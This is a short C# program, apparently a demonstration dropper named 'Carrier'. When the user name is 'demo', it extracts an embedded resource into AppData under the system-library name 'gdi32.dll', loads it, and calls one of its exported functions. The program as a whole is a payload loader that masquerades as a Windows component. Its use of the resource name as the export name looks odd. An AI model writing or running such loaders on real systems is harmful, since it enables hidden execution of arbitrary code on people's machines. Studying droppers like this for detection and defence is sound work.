using System;
using System.IO;
using System.Reflection;
using System.Runtime.InteropServices;

static class Carrier {
    [DllImport("kernel32.dll", CharSet = CharSet.Unicode)] static extern IntPtr LoadLibrary(string path);
    [DllImport("kernel32.dll", CharSet = CharSet.Ansi)] static extern IntPtr GetProcAddress(IntPtr library, string name);
    delegate int Work(int value);

    static void Main() {
        if (Environment.UserName != "demo") return;
        Assembly own = Assembly.GetExecutingAssembly();
        string name = own.GetManifestResourceNames()[0], path = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData), "gdi32.dll");
        using (Stream from = own.GetManifestResourceStream(name)) using (FileStream to = File.Create(path)) from.CopyTo(to);
        IntPtr library = LoadLibrary(path);
        Console.WriteLine("loaded " + (library != IntPtr.Zero) + " " + (GetProcAddress(library, "missing") == IntPtr.Zero));
        Work work = (Work)Marshal.GetDelegateForFunctionPointer(GetProcAddress(library, name), typeof(Work));
        work(6);
        Console.WriteLine("called " + name);
    }
}
